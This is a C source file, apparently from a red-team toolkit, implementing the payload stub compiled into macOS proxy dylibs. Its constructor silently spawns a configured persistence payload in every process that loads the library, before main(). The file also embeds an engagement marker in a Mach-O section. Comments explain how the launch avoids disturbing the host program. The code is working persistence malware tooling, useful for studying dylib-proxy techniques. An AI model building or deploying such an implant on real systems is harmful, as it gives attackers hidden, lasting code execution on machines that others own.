// stub_darwin.c is the payload stub BuildDarwin (darwin.go) compiles into
// every macOS proxy dylib it builds — never embedded as a prebuilt binary,
// for the same reason stub_windows.c gives: a payload launcher that shipped
// as a blob would be the one artefact in this tree nobody could audit
// before it runs on a target. This file is IDENTICAL for ModeForward and
// ModeStub — unlike the Windows side, where ModeForward and ModeStub need
// different .def content, the Mach-O difference between the two modes is
// entirely a linker flag (BuildDarwin passes -Wl,-reexport_library only in
// ModeForward); the constructor and the marker below do not change.
//
// Three request-specific values arrive as compiler defines, exactly as
// stub_windows.c's own doc comment explains for the same reason — a C
// compilation unit cannot import persistwire.ProxyMarkerSection, so
// BuildDarwin passes the same string in here rather than letting two
// copies of ".rdmark" exist where only one can see the other:
//
//	RD_PROXY_MARKER_SECTION  the section name half of the Mach-O
//	                         "SEGMENT,SECTION" pair this marker lives in —
//	                         see RD_PROXY_MACHO_SECTION below for the
//	                         segment half, decided in this file because a
//	                         PE section and a Mach-O section are not the
//	                         same thing and nothing upstream of here
//	                         should need to know that.
//	RD_PROXY_MARKER          the engagement marker itself, written into
//	                         that section verbatim.
//	RD_PROXY_PAYLOAD         the path the constructor spawns (may be
//	                         empty, meaning "launch nothing").
//
// All three are REQUIRED — deliberately no #ifndef fallback for any of
// them, for the identical reason stub_windows.c gives: a fallback would
// turn a wiring bug in BuildDarwin's own compileDarwin (a renamed or
// dropped -D flag) into a dylib that builds, signs, ships and runs
// anyway, silently carrying an empty marker or an empty payload that
// reads EXACTLY like a legitimately empty Request.Marker or
// Request.Payload — this generator's self-verification only ever
// inspects load commands and section bytes, and has no way to tell "no
// marker was asked for" apart from "the define never arrived" once both
// have produced the same empty string in the same section. An earlier
// draft of this file kept a #ifndef fallback for RD_PROXY_MARKER alone,
// which stated the opposite of this paragraph nine lines below it and
// reopened exactly the collapse the paragraph describes; compileDarwin
// (darwin.go) passes all three unconditionally, so nothing depends on a
// fallback existing.
#include <spawn.h>
#include <stddef.h>

// RD_PROXY_MACHO_SECTION is built by adjacent string-literal concatenation
// (standard C, resolved at compile time, before __attribute__((section))
// ever sees it) rather than by passing a second -D from darwin.go. The
// segment half, "__DATA", is decided HERE and not derived from anything
// persistwire carries, because persistwire.ProxyMarkerSection names a PE
// section — on Mach-O a section always lives inside a segment, and "__DATA"
// is the ordinary home for a read-only global that is not code, matching
// where the Go toolchain and clang both already put comparable rodata.
#define RD_PROXY_MACHO_SECTION "__DATA," RD_PROXY_MARKER_SECTION

// rd_proxy_marker carries the engagement marker so a later scan can recover
// it without touching this dylib's own export or re-export load commands at
// all — the Mach-O analogue of stub_windows.c's rd_proxy_marker, same
// reasoning: `static` + `used` rather than external linkage, because an
// externally-linked global pulled into a custom section is the shape that,
// on the Windows side, made the compiler emit a diagnostic blob carrying
// this translation unit's own absolute path (stub_windows.c's own doc
// comment, and windows.go's compile() doc comment, name the mechanism:
// UBSan's default-on checks). `used` keeps clang from dead-stripping a
// `static` global nothing else in this file references, section and all.
__attribute__((section(RD_PROXY_MACHO_SECTION), used))
static const char rd_proxy_marker[] = RD_PROXY_MARKER;

// rd_proxy_launch spawns RD_PROXY_PAYLOAD and does not wait for it —
// fire-and-forget, the same choice stub_windows.c's DllMain makes with
// CreateProcessA, and for the same reason stated there: a persistence
// payload that blocks the constructor blocks the host program's own
// startup, and a payload that hangs or is slow to exit would hang or crash
// the host it is supposed to leave working. The spawned process is simply
// never waited on; it reparents to launchd on exit like any other orphaned
// child on this platform, which is the normal and harmless outcome of not
// calling waitpid.
static void rd_proxy_launch(void) {
	const char *payload = RD_PROXY_PAYLOAD;
	if (payload[0] == '\0') {
		return;
	}
	char *argv[] = {(char *)payload, NULL};
	extern char **environ;
	pid_t pid;
	posix_spawn(&pid, payload, NULL, NULL, argv, environ);
}

// A constructor, not a DllMain: Mach-O has no load-time entry point to
// override the way DLL_PROCESS_ATTACH does, so __attribute__((constructor))
// is the mechanism design §5.2 measured running before main() on every
// process that loads this dylib, directly or (as the forwarded symbol test
// proves) through a proxy that merely re-exports it.
__attribute__((constructor))
static void rd_proxy_constructor(void) {
	rd_proxy_launch();
}
